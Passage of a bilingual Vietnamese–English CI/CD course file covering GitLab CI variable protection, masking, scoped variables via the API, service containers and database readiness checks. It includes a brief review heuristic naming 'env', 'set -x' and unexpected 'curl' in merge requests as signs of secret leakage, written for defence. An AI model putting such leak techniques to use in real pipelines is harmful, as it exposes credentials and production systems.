<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Sửa biến bằng API</span><span class="lz-d">Khi biến và token còn đó.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Dọn dẹp</span><span class="lz-d">Trả lại tệp CI cũ, xoá biến, thu hồi token.</span></div>
</div>
<p><strong>Bước 1.</strong> Trong repo <code>labflow</code>, ghi lại commit hiện tại của <code>main</code> để lát nữa lấy lại tệp CI cũ, rồi tạo nhánh:</p>
<pre><code class="language-bash">git fetch origin
truoc=$(git rev-parse origin/main)
git switch -c thu-bien origin/main</code></pre>
<p>Thay nội dung <code>.gitlab-ci.yml</code> bằng tệp dưới đây, commit rồi <code>git push -u origin thu-bien</code>:</p>
<pre><code class="language-yaml"># Chỉ báo CÓ hay KHÔNG, không in giá trị
.xem:
  image: node:22
  script:
    - 'if [ -n "&#36;{KUBECONFIG:-}" ]; then echo "co KUBECONFIG"; else echo "KHONG co KUBECONFIG"; fi'
    - 'if [ -n "&#36;{API_TOKEN:-}" ]; then echo "co API_TOKEN"; else echo "KHONG co API_TOKEN"; fi'

xem-staging:
  extends: .xem
  tags: [jgc-lab]
  environment: staging

xem-production:
  extends: .xem
  tags: [jgc-lab]
  environment: production</code></pre>
<p><strong>Bước 2.</strong> Kiểm rằng <code>main</code> đang được bảo vệ (Settings → Repository → Branch rules). Tạo merge request từ <code>thu-bien</code> vào <code>main</code> và merge. Pipeline của <code>main</code> lúc này chạy hai job <code>xem-*</code>; nếu không thấy pipeline, vào Build → Pipelines → New pipeline, chọn <code>main</code>. Không cần và không nên bỏ bảo vệ nhánh. Chỉ làm trên project thực hành: trong lúc tệp thử nằm trên <code>main</code>, pipeline thật của project bị thay thế.</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab Runner, không đăng nhập GitLab) — trên máy bạn, cần thấy:</strong> trên nhánh <code>thu-bien</code> (không bảo vệ), <code>xem-staging</code> báo có KUBECONFIG và không có API_TOKEN; <code>xem-production</code> báo không có cả hai. Trên <code>main</code> được bảo vệ: cả hai job có API_TOKEN, chỉ <code>xem-staging</code> có KUBECONFIG. <strong>Đạt khi:</strong> bốn log khớp đúng mô tả này và không log nào chứa giá trị.</p></div>
<p><strong>Bước 3.</strong> Muốn sửa một biến có environment scope bằng API, chỉ rõ bản nào bằng <code>filter[environment_scope]</code> (cần khi nhiều bản trùng tên). Lưu thành <code>sua-bien.sh</code> trong <code>b74</code>. Biến <code>GITLAB_TOKEN</code> đọc trong <code>tao-bien.sh</code> đã mất khi script đó kết thúc, nên script này hỏi lại token và tự tạo tệp <code>kubeconfig-moi.yaml</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Sửa bản KUBECONFIG của scope staging. Chạy trong thư mục b74.
set -euo pipefail
: "&#36;{PROJECT_ID:?đặt PROJECT_ID trước}"
read -r -s -p "Access token (scope api): " GITLAB_TOKEN; echo

printf 'apiVersion: v1&#92;nkind: Config&#92;ncurrent-context: gia-moi&#92;n' &gt; kubeconfig-moi.yaml

# Phản hồi có chứa giá trị biến: ở đây là giá trị giả nên cho in ra
curl --fail-with-body --silent --show-error --request PUT &#92;
  --header "PRIVATE-TOKEN: $GITLAB_TOKEN" &#92;
  "https://gitlab.com/api/v4/projects/$PROJECT_ID/variables/KUBECONFIG" &#92;
  --form "value=&lt;kubeconfig-moi.yaml" &#92;
  --form "filter[environment_scope]=staging"
echo
rm kubeconfig-moi.yaml</code></pre>
<p>Chạy <code>PROJECT_ID=12345678 bash sua-bien.sh</code>.</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không gọi API GitLab) — trên máy bạn, cần thấy:</strong> API trả về mô tả biến vừa sửa, với scope <code>staging</code>. <strong>Đạt khi:</strong> giá trị trả về có <code>current-context: gia-moi</code> và biến <code>API_TOKEN</code> không đổi.</p></div>
<p><strong>Bước 4.</strong> Trả <code>.gitlab-ci.yml</code> của <code>main</code> về bản cũ, cũng qua merge request. Gõ lần lượt các lệnh này trong terminal đã dùng ở bước 1 (đừng chạy thành script riêng, vì biến <code>truoc</code> không được truyền sang):</p>
<pre><code class="language-bash"># Chạy trong thư mục repo labflow, ở đúng terminal đã đặt biến "truoc"
git fetch origin
git switch -c tra-ci origin/main
git checkout "$truoc" -- .gitlab-ci.yml
git commit -m "ci: restore pipeline file"
git push -u origin tra-ci</code></pre>
<p>Tạo merge request từ <code>tra-ci</code> vào <code>main</code> và merge. Sau đó xoá hai biến, thu hồi token, xoá nhánh <code>thu-bien</code> và <code>tra-ci</code>. Kiểm lần cuối: <code>git fetch origin</code> rồi <code>git diff "$truoc" origin/main -- .gitlab-ci.yml</code> không in gì, và <code>main</code> vẫn được bảo vệ.</p>

<h3>Ba nền cạnh nhau, và cuongthai.com</h3>
<table><thead><tr><th>Câu hỏi</th><th>GitHub Actions</th><th>Jenkins</th><th>GitLab CI</th></tr></thead><tbody>
<tr><td>Bí mật cất ở đâu</td><td>Secrets của repo, org, environment</td><td>Kho credentials, theo global/folder</td><td>Biến của project, group, instance</td></tr>
<tr><td>Job nhận thế nào</td><td>Phải khai trong workflow</td><td>Mượn bằng <code>withCredentials</code></td><td>Mặc định có sẵn trong mọi job đủ điều kiện</td></tr>
<tr><td>Bí mật dạng tệp</td><td>Tự ghi ra tệp</td><td>Secret file</td><td>Biến kiểu File</td></tr>
</tbody></table>
<p>Dòng giữa là khác biệt lớn nhất: ở GitLab, mặc định là "ai cũng nhận", bạn phải chủ động thu hẹp. Phía Jenkins đã học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">bài 4.2</a>; kho bí mật bên ngoài và token ngắn hạn ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">bài 4.4</a>.</p>
<p><strong>Với cuongthai.com</strong> (một VPS, Compose, script deploy chạy tay): bí mật nằm trong tệp <code>.env</code> trên VPS, GitHub Actions chỉ chạy lint/typecheck nên CI không cần cầm chìa khoá production. Cách đó vẫn đủ khi một người deploy. Biến CI/CD đáng dùng khi pipeline tự deploy, nhiều người cùng đẩy mã, hoặc có từ hai môi trường trở lên cần giá trị khác nhau. Đổi lại, bạn phải quản thêm: ai là Maintainer, nhánh nào được bảo vệ.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Bí mật production bật Protected, có environment scope; người đổi được chúng là số ít Maintainer.</li>
<li>Giá trị dùng chung đặt ở group, có tài liệu ghi ai sở hữu, khi nào xoay (đổi mới).</li>
<li>Runner deploy production tách riêng, bật protected (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">bài 6.3</a>).</li>
<li>Nơi yêu cầu cao dùng trình quản lý bí mật bên ngoài; tài liệu GitLab cũng nói biến kém an toàn hơn cách đó.</li>
<li>Thay đổi tệp CI được review như mã. Thấy <code>env</code>, <code>set -x</code>, <code>curl</code> lạ trong merge request thì dừng, đừng bấm chạy.</li>
<li>Việc intern hay được giao: sửa job đỏ vì thiếu biến, thêm kiểm <code>:?</code> đầu script (trong YAML nhớ bọc cả dòng: <code>- ': "&#36;{API_TOKEN:?missing API_TOKEN}"'</code>), dọn bí mật ghi trong YAML. Bạn thường không có quyền Maintainer, nên hãy mô tả rõ cần biến gì, scope nào, khi nhờ người khác tạo. Đừng gửi giá trị qua chat nhóm.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>Intern/fresher — "Protected và Masked khác nhau thế nào?"</strong> Trả lời mẫu: Protected quyết định pipeline nào <em>nhận được</em> biến (chỉ nhánh/tag được bảo vệ); Masked chỉ che giá trị trong log của job đã nhận. <em>Hỏi tiếp:</em> "Vì sao Masked không đủ?" (job vẫn gửi giá trị đi nơi khác, hoặc in bản đã biến đổi). <em>Lỗi hay gặp:</em> nói Masked là mã hoá.</p>
<p><strong>Intern/fresher — "Job deploy báo biến rỗng, bạn soát gì?"</strong> Trả lời mẫu: biến có Protected không và ref có được bảo vệ không; environment của job có khớp scope không; tên biến; merge request pipeline hay branch pipeline. <em>Hỏi tiếp:</em> "Vì sao đừng chữa bằng cách tắt Protected?" (mọi nhánh sẽ nhận bí mật). <em>Lỗi hay gặp:</em> in biến ra log để xem.</p>
<p><strong>1–2 năm — "Biến ở YAML và Settings trùng tên, cái nào thắng? Vì sao quan trọng?"</strong> Trả lời mẫu: Settings thắng; pipeline variable còn mạnh hơn. Nó giải thích những lỗi "tệp ghi một đằng, job chạy một nẻo". <em>Hỏi tiếp:</em> "Vì sao nên giới hạn ai truyền pipeline variable?" (đổi được đích gửi bí mật hay hành vi script). <em>Lỗi hay gặp:</em> cho rằng tệp trong Git luôn là tiếng nói cuối.</p>
<p><strong>3 năm trở lên — "Thiết kế việc cấp kubeconfig cho pipeline."</strong> Trả lời mẫu: biến kiểu File, mỗi môi trường một bản theo scope, production Protected trên runner riêng, danh tính quyền hẹp theo namespace; tốt hơn nữa là không lưu khoá dài hạn (GitLab agent cho Kubernetes, hoặc token ngắn hạn qua OIDC). <em>Hỏi tiếp:</em> "Vì sao Maintainer vẫn là rủi ro?" (đổi được biến, nhánh bảo vệ và pipeline). <em>Lỗi hay gặp:</em> dùng một kubeconfig quyền admin cho mọi môi trường.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>01-ai-thay-gi.mjs</code>. Xoá dòng <code>NODE_ENV</code> trong <code>kho-bien.yml</code>, đoán trước giá trị mới của job <code>test</code>, chạy lại.</li>
<li>Thêm vào <code>gia-tri-thu.json</code> một mật khẩu giả của bạn nghĩ ra, đoán che được không, chạy <code>02-che-duoc-khong.mjs</code>.</li>
<li>Chạy <code>04-bien-kieu-tep.mjs</code>. Sửa <code>current-context</code> trong chương trình thành <code>labflow-production</code> (sửa cả tên context ở mục <code>contexts</code>) và xem hai lời gọi script đảo kết quả.</li>
<li>Chạy bộ soi trên <code>.gitlab-ci.yml</code> của project <code>labflow</code> của bạn.</li>
<li>Làm "Chạy thử 2" trên GitLab.com.</li>
</ol><p><strong>Đạt khi:</strong> bước 1 job <code>test</code> in <code>NODE_ENV     test  &lt;- yml chung</code>; bước 3 lời gọi mong <code>labflow-production</code> in "đúng cụm"; bước 5 bốn log khớp mô tả và không lộ giá trị nào.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">precedence (thứ tự ưu tiên)</span><span class="v">Quy định biến nào thắng khi trùng tên.</span></div>
<div class="kv"><span class="k">protected variable (biến được bảo vệ)</span><span class="v">Chỉ tới pipeline của nhánh/tag được bảo vệ.</span></div>
<div class="kv"><span class="k">masked (được che)</span><span class="v">Giá trị bị thay bằng [MASKED] trong log, nếu đúng điều kiện.</span></div>
<div class="kv"><span class="k">file type variable (biến kiểu tệp)</span><span class="v">Giá trị ghi ra tệp tạm, biến chứa đường dẫn.</span></div>
<div class="kv"><span class="k">environment scope (phạm vi môi trường)</span><span class="v">Biến chỉ tới job có environment khớp.</span></div>
<div class="kv"><span class="k">pipeline variable (biến lúc chạy)</span><span class="v">Biến truyền khi tạo pipeline, đè cả biến project.</span></div>
<div class="kv"><span class="k">kubeconfig (tệp đăng nhập cụm)</span><span class="v">Địa chỉ cụm, danh tính và context cho kubectl.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Biến trong YAML ai đọc repo cũng thấy; bí mật để ở Settings hoặc kho bí mật ngoài.</li>
<li>Pipeline variable thắng project, project thắng group, group thắng instance, và tất cả đều thắng YAML.</li>
<li>Protected quyết định ai nhận biến; environment scope chỉ chọn đúng bản.</li>
<li>Masked đòi một dòng, không khoảng trắng, từ 8 ký tự, và chỉ che đúng chuỗi đã lưu.</li>
<li>Biến kiểu File đưa đường dẫn, hợp cho kubeconfig; <code>cat</code> tệp đó là lộ.</li>
<li>Soát log, debug trace, artifact, dotenv và mọi mã chạy trong job; đã lộ thì thu hồi trước.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Thứ tự ưu tiên, điều kiện che, biến Protected và kiểu File.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipeline_security/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡</span>
  <span class="lc-body"><span class="lc-title">GitLab — Pipeline security</span><span class="lc-sub">Cách giữ bí mật trong pipeline và vì sao nên cân nhắc trình quản lý bí mật.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/dotenv_variables/" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">GitLab — dotenv variables</span><span class="lc-sub">Truyền biến giữa job, kèm cảnh báo không đưa bí mật vào.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/api/project_level_variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🧰</span>
  <span class="lc-body"><span class="lc-title">GitLab API — project variables</span><span class="lc-sub">Tham số tạo, sửa biến và cách chọn theo environment scope.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Advisory CVE-2025-30066</span><span class="lc-sub">Action bị chèn mã làm lộ bí mật trong log CI.</span></span>
</a>
</div>
`,
    },
    {
      title: "7.5 — Service containers, scheduled pipelines, pipeline triggers and the API, retry/timeout/interruptible|||7.5 — Service container, pipeline theo lịch, trigger pipeline qua API, retry/timeout/interruptible",
      slug: "jgc-7-5-services-lich",
      type: "LESSON",
      isFreePreview: true,
      description: "Cho job một PostgreSQL tạm, hẹn giờ pipeline, gọi pipeline bằng trigger token, đặt timeout/retry đúng chỗ và huỷ pipeline cũ mà không cắt ngang deploy.",
      // tiêu đề Gemini đề xuất (chưa dùng): 7.5 — Services, scheduled pipelines, triggers and the API, retry/timeout/interruptible|||7.5 — Service container, lịch, trigger qua API, retry/timeout/interruptible
      content: `${SL('jgc-07-5')}
<div class="ml-en">
<span class="eyebrow">Chapter 7 · Lesson 7.5 · services, schedules, triggers, cancel and retry</span>
<h2>A good pipeline does more than run on push: it builds its own test database, runs on a clock, takes orders from other systems and knows when to stop</h2>
<p class="lead">Four questions: how to give a job a temporary PostgreSQL, how to schedule a pipeline, how another system starts one, and when to cancel or retry a job. Afterwards you can write a <code>.gitlab-ci.yml</code> with integration tests, a nightly job and a cancel-old-pipelines rule that never cuts a deploy in half.</p>
<p>First week of an internship: on Monday a teammate asks "where is the nightly test report? Nothing for three days". Nothing is red, because the nightly pipeline <strong>never ran</strong>. The person who created the schedule has left the project. This lesson tells you where to look.</p>

<div class="callout ok"><p>↪ Covered in <a href="/courses/github-actions/learn?lessonSlug=ga-13-3-bao-mat-self-hosted">GitHub Actions 13.3 — service containers</a>: <code>services:</code> are side containers that live with the job, and without a readiness check tests turn flaky. <a href="/courses/github-actions/learn?lessonSlug=ga-1-3-lich-cron">1.3 — schedule</a>: a schedule is not accurate to the second. <a href="/courses/github-actions/learn?lessonSlug=ga-7-2-concurrency">7.2 — concurrency</a>: cancelling the older run suits tests, not deploys. Here we only cover what GitLab does differently.</p></div>

<p><strong>You need:</strong> the <code>jgc-lab</code> folder with <code>js-yaml</code> installed, the <code>labflow</code> project and a docker-executor runner tagged <code>jgc-lab</code> from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>; Node 22 or later; bash, curl and jq (a JSON reader). On Windows use WSL. Create <code>jgc-lab/b75</code>; all files of this lesson sit side by side there. Program output is printed in Vietnamese, exactly as it ran.</p>

<h3>Analogy: a kitchen rented per shift</h3>
<p>Each job is a cooking shift. A <strong>service container</strong> is a fridge rented for that shift and returned afterwards. A <strong>pipeline schedule</strong> is the alarm clock that calls the night shift. A <strong>trigger token</strong> is a private phone number: whoever knows it can order. <strong>timeout</strong> is closing time, <strong>retry</strong> is cooking again after a power cut, and <strong>interruptible</strong> marks a dish you may abandon when the customer changes the order.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">push / merge request</div><div class="lz-nsub">someone changes code, see lesson 6.4</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">schedule</div><div class="lz-nsub">GitLab's clock, source is schedule</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">trigger token / API</div><div class="lz-nsub">another system calls, source is trigger or api</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">pipeline</div><div class="lz-nsub">workflow:rules and rules read CI_PIPELINE_SOURCE and decide which jobs exist</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">job on a runner</div><div class="lz-nsub">may have services, has a time limit, can be cancelled or retried</div></div></div>
</div>
<p><code>CI_PIPELINE_SOURCE</code> is a variable set by GitLab that says <strong>what created the pipeline</strong>. Remember it; the whole lesson leans on it.</p>

<h3>The CI file for this lesson</h3>
<p>Save it as <code>labflow.gitlab-ci.yml</code> in <code>b75</code> (rename it to <code>.gitlab-ci.yml</code> on GitLab). Do not try to understand it all at once; each block is explained below. To stay short it drops the tag rule from lesson 6.4.</p>
<pre><code class="language-yaml">workflow:
  auto_cancel:
    on_new_commit: conservative
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_PIPELINE_SOURCE == "schedule"
    - if: $CI_PIPELINE_SOURCE == "trigger"
    - if: $CI_COMMIT_BRANCH &amp;&amp; $CI_OPEN_MERGE_REQUESTS
      when: never
    - if: $CI_COMMIT_BRANCH

stages: [test, deploy]

default:
  image: node:22
  tags: [jgc-lab]
  interruptible: true

test:
  stage: test
  timeout: 10 minutes
  retry:
    max: 2
    when: [runner_system_failure, api_failure]
  script:
    - ./ci/test.sh

test-tich-hop:
  stage: test
  image: postgres:17-alpine
  services:
    - name: postgres:17-alpine
      alias: db
  variables:
    POSTGRES_USER: labflow
    POSTGRES_DB: labflow_test
    POSTGRES_HOST_AUTH_METHOD: trust
    DATABASE_URL: postgresql://labflow@db:5432/labflow_test
  timeout: 10 minutes
  script:
    - ./ci/cho-db.sh 30
    - psql "$DATABASE_URL" -v ON_ERROR_STOP=1 -f ci/tich-hop.sql

smoke-dem:
  stage: test
  rules:
    - if: $CI_PIPELINE_SOURCE == "schedule"
  script:
    - ./ci/smoke.sh

deploy-thu:
  stage: deploy
  interruptible: false
  resource_group: staging
  timeout: 15 minutes
  rules:
    - if: $CI_PIPELINE_SOURCE != "schedule" &amp;&amp; $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
  script:
    - echo "deploy thu $CI_COMMIT_SHORT_SHA"</code></pre>

<h3>services: a private PostgreSQL for each job</h3>
<p>An <strong>integration test</strong> runs your code together with the real thing next to it, here a database. Job <code>test-tich-hop</code> has two containers:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Runner creates the service</span><span class="lz-d">A postgres:17-alpine container, with the extra host name db.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Port check</span><span class="lz-d">The runner tries a TCP connection to the port the image exposes (EXPOSE).</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Job container</span><span class="lz-d">Runs the script and talks to db:5432 over the internal network.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Clean-up</span><span class="lz-d">Services stop whether the job passes or fails. Their data is gone.</span></div>
</div>
<p>Three differences from GitHub Actions:</p>
<ul>
<li><strong>There is no <code>ports:</code> key.</strong> The job calls the service by host name, not <code>localhost</code> (docker executor).</li>
<li><strong>The host name comes from the image name:</strong> drop everything after <code>:</code>, turn <code>/</code> into <code>__</code> (first name) and <code>-</code> (second name). <code>alias</code> adds a short extra name.</li>
<li><strong>The shell executor cannot run <code>services:</code>.</strong> GitLab Runner's compatibility chart marks docker and kubernetes as supported, shell as not.</li>
</ul>
<p>See the names for yourself. Save as <code>01-dich-vu.mjs</code> and run <code>node 01-dich-vu.mjs</code> inside <code>b75</code>:</p>
<pre><code class="language-javascript">// SIMULATION: which host name reaches a service, which variables it receives.
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab Runner thật) — quy tắc theo docs.gitlab.com/ci/services');
const ci = yaml.load(fs.readFileSync(new URL('labflow.gitlab-ci.yml', import.meta.url), 'utf8'));

function tenMay(s) {
  const { name, alias } = typeof s === 'string' ? { name: s } : s;
  const goc = name.split(':')[0];                    // drop everything after the colon
  const mac = [...new Set([goc.replaceAll('/', '__'), goc.replaceAll('/', '-')])];
  return alias ? [...mac, ...alias.split(/[ ,]+/)] : mac;
}

for (const [ten, job] of Object.entries(ci)) {
  if (!job?.services) continue;
  console.log(&#96;job &#36;{ten}&#96;);
  for (const s of job.services) console.log(&#96;  &#36;{s.name ?? s} -&gt; tên máy: &#36;{tenMay(s).join(', ')}&#96;);
  console.log(&#96;  biến YAML cũng vào service: &#36;{Object.keys(job.variables).join(', ')}&#96;);
}

console.log('--- thử thêm với ảnh có dấu / trong tên');
for (const s of ['postgres:17-alpine', 'nhom/postgres-gis:17', { name: 'redis:7-alpine', alias: 'cache' }]) {
  console.log(&#96;&#36;{s.name ?? s} -&gt; &#36;{tenMay(s).join(', ')}&#96;);
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab Runner thật) — quy tắc theo docs.gitlab.com/ci/services
job test-tich-hop
  postgres:17-alpine -&gt; tên máy: postgres, db
  biến YAML cũng vào service: POSTGRES_USER, POSTGRES_DB, POSTGRES_HOST_AUTH_METHOD, DATABASE_URL
--- thử thêm với ảnh có dấu / trong tên
postgres:17-alpine -&gt; postgres
nhom/postgres-gis:17 -&gt; nhom__postgres-gis, nhom-postgres-gis
redis:7-alpine -&gt; redis, cache</div>
<p>The simulation applies the naming rule only. It creates no container, pulls no image, and does not handle names with a registry port or a digest (image hash).</p>

<h3>Which variables reach the service</h3>
<p>Variables declared under <code>variables:</code> in YAML (global or job) are also passed to services. So <code>POSTGRES_USER</code> and <code>POSTGRES_DB</code> on the job are enough for the postgres image to create the user and database. By contrast, <strong>variables set in Settings → CI/CD → Variables are not passed to services</strong>. To use one, copy it through YAML: <code>POSTGRES_PASSWORD: $MAT_KHAU_TEST</code> (a name you choose, see <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">lesson 7.4</a>).</p>
<p><code>POSTGRES_HOST_AUTH_METHOD: trust</code> means the database asks for no password. That is acceptable only because it is empty, lives for minutes and belongs to one job. <strong>Never</strong> do this to a real database. And never point a test <code>DATABASE_URL</code> at a real one: on 10/10/2026, running tests on a personal machine with real storage keys left test junk in cuongthai.com's production bucket. With a database it would be worse.</p>

<h3>"Port open" is not "database ready"</h3>
<p>The runner checks the TCP port only; it does not ask whether the database can answer a query. According to the runner configuration docs it waits up to <code>wait_for_services_timeout</code> seconds (default 30). If that fails the log shows the warning <code>Service … probably didn't start properly</code>; do not rely on it to stop your tests. A fake server that opens its port at once but is ready only after 1.5 seconds shows the gap. Save as <code>02-cong-mo.mjs</code>:</p>
<pre><code class="language-javascript">// "Port open" is not "database ready". A fake server, NOT PostgreSQL.
import net from 'node:net';

const CONG = 20400;
const bat = Date.now();
const may = net.createServer((s) =&gt; {
  s.on('error', () =&gt; {});
  s.once('data', () =&gt; s.end(Date.now() - bat &lt; 1500 ? 'dang khoi dong' : 'san sang'));
});
await new Promise((r) =&gt; may.listen(CONG, '127.0.0.1', r));

// style 1: open a TCP connection and close it
const congMo = () =&gt; new Promise((r) =&gt; {
  const s = net.connect(CONG, '127.0.0.1', () =&gt; { s.end(); r(true); });
  s.on('error', () =&gt; r(false));
});
// style 2: ask a real question and read the answer
const hoi = () =&gt; new Promise((r, hong) =&gt; {
  const s = net.connect(CONG, '127.0.0.1', () =&gt; s.write('SELECT 1'));
  s.once('data', (d) =&gt; { s.end(); r(String(d)); });
  s.on('error', hong);
});

try {
  console.log(&#96;kiểm cổng TCP : &#36;{(await congMo()) ? 'mở' : 'đóng'}&#96;);
  console.log(&#96;test chạy ngay: &#36;{await hoi()}&#96;);
  let lan = 1;
  while ((await hoi()) !== 'san sang') { lan++; await new Promise((r) =&gt; setTimeout(r, 500)); }
  console.log(&#96;chờ đúng cách : san sang ở lần hỏi thứ &#36;{lan}&#96;);
} finally {
  may.close();
}</code></pre>
<div class="out">kiểm cổng TCP : mở
test chạy ngay: dang khoi dong
chờ đúng cách : san sang ở lần hỏi thứ 4</div>
<p>The attempt count comes from one run on the authoring machine (macOS arm64, Node 26.8.1); yours may differ. The fix is to let the job itself ask until the database answers, <strong>with a limit on attempts</strong>. Save as <code>cho-db.sh</code>:</p>
<pre><code class="language-bash">#!/bin/sh
# Usage: ci/cho-db.sh [attempts]. Needs DATABASE_URL.
set -eu
: "&#36;{DATABASE_URL:?thiếu DATABASE_URL}"
han="&#36;{1:-30}"
lan=1
until pg_isready -d "$DATABASE_URL" -q; do
  if [ "$lan" -ge "$han" ]; then
    echo "CSDL chưa sẵn sàng sau $han lần thử" &gt;&amp;2
    exit 1
  fi
  lan=$((lan + 1))
  sleep 1
done
echo "CSDL sẵn sàng ở lần thử thứ $lan"</code></pre>
<p><code>pg_isready</code> ships with PostgreSQL and exits 0 when the server accepts connections. You need no PostgreSQL to try the script: <code>03-cho-db.mjs</code> puts a fake <code>pg_isready</code> first on <code>PATH</code> and runs that very file.</p>
<pre><code class="language-javascript">// Really runs cho-db.sh, with a fake pg_isready (no PostgreSQL needed).
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { spawnSync } from 'node:child_process';

const kich = fileURLToPath(new URL('cho-db.sh', import.meta.url));
const tam = fs.mkdtempSync(path.join(os.tmpdir(), 'b75-'));
// fake: exits 2 ("no response") until call number SAN_SANG
fs.writeFileSync(path.join(tam, 'pg_isready'), &#96;#!/bin/sh
n=$(($(cat "$DEM" 2&gt;/dev/null || echo 0) + 1))
echo "$n" &gt; "$DEM"
[ "$n" -ge "$SAN_SANG" ] || exit 2
&#96;, { mode: 0o755 });

try {
  for (const [tieuDe, sanSang, han] of [['CSDL lên sau vài giây', 4, 30], ['CSDL không bao giờ lên', 999, 3]]) {
    console.log(&#96;--- &#36;{tieuDe}&#96;);
    const r = spawnSync('sh', [kich, String(han)], {
      encoding: 'utf8', timeout: 15000,
      env: {
        PATH: &#96;&#36;{tam}:&#36;{process.env.PATH}&#96;, SAN_SANG: String(sanSang),
        DEM: path.join(tam, &#96;dem-&#36;{sanSang}&#96;), DATABASE_URL: 'postgresql://labflow@db:5432/labflow_test',
      },
    });
    process.stdout.write(r.stdout + r.stderr);
    console.log(&#96;mã thoát: &#36;{r.status}&#96;);
  }
} finally {
  fs.rmSync(tam, { recursive: true, force: true });
}</code></pre>
<div class="out">--- CSDL lên sau vài giây
CSDL sẵn sàng ở lần thử thứ 4
mã thoát: 0
--- CSDL không bao giờ lên
CSDL chưa sẵn sàng sau 3 lần thử
mã thoát: 1</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — replacing the wait loop with <code>sleep 10</code>.</strong> A fast machine wastes time, a busy one still needs more, and tests fail at random. A bounded loop moves on as soon as the database is ready and says why when it really fails. If the service image exposes several ports, the variable <code>HEALTHCHECK_TCP_PORT</code> (in the service's <code>variables</code>) tells the runner which one to check.</p></div>

<h3>What an integration test catches that a unit test misses</h3>
<p>LabFlow's <code>trungLich</code> function refuses overlapping room bookings in code. But two requests arriving together can both see "nobody booked it". A PostgreSQL <code>EXCLUDE</code> constraint (no two rows may "collide") blocks it in the database. Only a real database can test that. Save as <code>tich-hop.sql</code>:</p>
<pre><code class="language-sql">CREATE EXTENSION IF NOT EXISTS btree_gist;

CREATE TABLE lich (
  id    serial PRIMARY KEY,
  phong text NOT NULL,
  tu    int  NOT NULL,
  den   int  NOT NULL CHECK (den &gt; tu),
  EXCLUDE USING gist (phong WITH =, int4range(tu, den) WITH &amp;&amp;)
);

-- back to back (7-9 then 9-11): must be accepted
INSERT INTO lich (phong, tu, den) VALUES ('A1', 7, 9), ('A1', 9, 11);

-- overlapping (8-10): the database must refuse
DO $$
BEGIN
  INSERT INTO lich (phong, tu, den) VALUES ('A1', 8, 10);
  RAISE EXCEPTION 'CSDL đã cho đặt trùng';
EXCEPTION WHEN exclusion_violation THEN
  RAISE NOTICE 'OK: CSDL chặn lịch trùng';
END
$$;</code></pre>
<p>Read this file as four points:</p>
<ul>
<li><code>EXCLUDE USING gist (phong WITH =, int4range(tu, den) WITH &amp;&amp;)</code> means: if a new row has the <strong>same room</strong> (<code>=</code>) <strong>AND</strong> its hours <strong>overlap</strong> (<code>&amp;&amp;</code>) those of an existing row, refuse it. A different room, or no overlap, is accepted. (<code>phong</code> is the room, <code>tu</code> the start hour, <code>den</code> the end hour.)</li>
<li><code>int4range(tu, den)</code> turns two integers into a range that includes the start and excludes the end. <code>int4range(7, 9)</code> does not contain 9, so a 9–11 booking is accepted; 8–10 overlaps and is refused.</li>
<li><code>USING gist</code> picks the GiST index type, which understands "overlaps". The <code>btree_gist</code> extension lets the same index also use <code>=</code> on the <code>phong</code> column.</li>
